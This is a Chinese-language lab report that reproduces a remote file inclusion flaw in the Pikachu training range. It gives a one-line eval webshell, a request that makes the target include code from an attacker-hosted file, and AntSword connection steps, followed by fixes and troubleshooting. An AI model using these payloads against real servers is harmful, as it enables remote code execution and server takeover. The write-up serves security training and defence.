# Pikachu File Inclusion (Remote) 漏洞复现报告

## 1. 漏洞概述

| 项目 | 说明 |
| --- | --- |
| 漏洞类型 | 远程文件包含（RFI）—— 包含远程服务器上的恶意文件 |
| 风险等级 | 严重（可直接执行任意 PHP 代码，获取 Webshell） |
| 影响范围 | `allow_url_include` 开启且未对包含路径做白名单校验的 PHP 应用 |

## 2. 环境说明

- **靶机**：Windows 10 + phpStudy（Apache 2.4 + PHP 5.2.17）
- **靶场**：Pikachu（`vul/fileinclude/fi_remote.php`）
- **攻击机**：本机（浏览器）+ 另一台机器或本地 Python HTTP 服务
- **辅助工具**：Python 3（用于搭建简易 HTTP 服务器）、蚁剑（可选）

## 3. 漏洞原理分析

`fi_remote.php` 的核心代码如下：

```
filename =_GET['filename'];
include "$filename";
```

- 与 LFI 不同，此处**没有拼接任何前缀**，用户传入的 `filename` 直接被 `include()` 处理。
- 当 PHP 配置 `allow_url_include = On` 时，`include()` 可以接受 `http://`、`ftp://` 等远程 URL。
- 攻击者在远程服务器放置包含 PHP 代码的文件（如 `evil.txt`），靶机包含该文件后，其中的 PHP 代码会在靶机上执行。

## 4. 复现步骤

### 4.1 前提：开启 `allow_url_include`

1. 打开 phpStudy → 设置 → 配置文件 → `php.ini`。
2. 搜索 `allow_url_include`，将其值改为 `On`。
3. 重启 Apache 服务。

验证是否生效：创建 `test.php`，内容 `<?php echo ini_get('allow_url_include'); ?>`，访问输出应为 `1` 或 `On`。

### 4.2 准备远程恶意文件

在攻击机（或本机另一端口）上创建一个包含 PHP 代码的文件 `evil.txt`：

```
<?php phpinfo(); ?>
```

也可以使用一句话木马：

```
<?php @eval($_POST['c']); ?>
```

在本机启动一个简单的 HTTP 服务（设攻击机 IP 为 `192.168.1.100`）：：

```
python -m http.server 9999
```

确保 `http://192.168.1.100:9999/evil.txt` 可访问。

### 4.3 发送 RFI 请求

构造 URL：

```
http://127.0.0.1/pikachu/vul/fileinclude/fi_remote.php?filename=http://192.168.1.100:9999/evil.txt&submit=提交查询
```

页面成功输出 phpinfo 信息 → **RFI 成功**。

### 4.4 获取 Webshell（可选）

若 `evil.txt` 包含一句话木马，可用蚁剑连接：

- URL：`http://127.0.0.1/pikachu/vul/fileinclude/fi_remote.php`
- 连接密码：`c`
- 连接成功后可直接管理文件、执行命令。

## 5. 风险分析

- 攻击者可远程执行任意 PHP 代码，完全控制服务器。
- 即使远程文件后缀为 `.txt`，只要包含 `<?php` 标签，PHP 就会解析执行。
- RFI 常被用于批量植入 Webshell、挖矿程序或发起二次攻击。

## 6. 修复建议

- **关闭 `allow_url_include`**：生产环境务必设为 `Off`（默认值）。
- **白名单校验**：只允许包含固定路径下的文件，拒绝 `http://`、`ftp://`、`data://` 等协议。
- **禁用危险函数**：在 `disable_functions` 中加入 `include`、`require`（需评估业务影响）。
- **WAF 规则**：拦截 `filename` 参数中包含 `http://`、`https://`、`ftp://` 的请求。

## 7. 排错记录

| 现象 | 原因 | 解决方法 |
|------|------|----------|
| 页面空白，无任何输出 | `allow_url_include` 未开启 | 检查 `php.ini` 并重启 Apache |
| `Warning: include(): Failed opening 'http://...'` | 远程 URL 不可达 | 检查网络连通性、防火墙、端口 |
| 远程文件内容原样输出（未解析 PHP） | 远程文件不含 `<?php` 标签或含有 BOM | 确认文件内容正确，使用纯文本编辑器 |
| 报错 `allow_url_fopen` 已开仍失败 | `allow_url_include` 需独立开启 | 确保 `allow_url_include = On` |
| 本地 Python 服务无法访问 | 防火墙阻止端口 | 临时关闭防火墙或添加入站规则 |

## 8. 参考资料

- Pikachu 源码：`vul/fileinclude/fi_remote.php`
- [PHP `allow_url_include` 文档](https://www.php.net/manual/en/filesystem.configuration.php#ini.allow-url-include)
- [OWASP Remote File Inclusion](https://owasp.org/www-community/attacks/Remote_File_Inclusion)
- [Pikachu 靶场官方仓库](https://github.com/zhuifengshaonianhanlu/pikachu)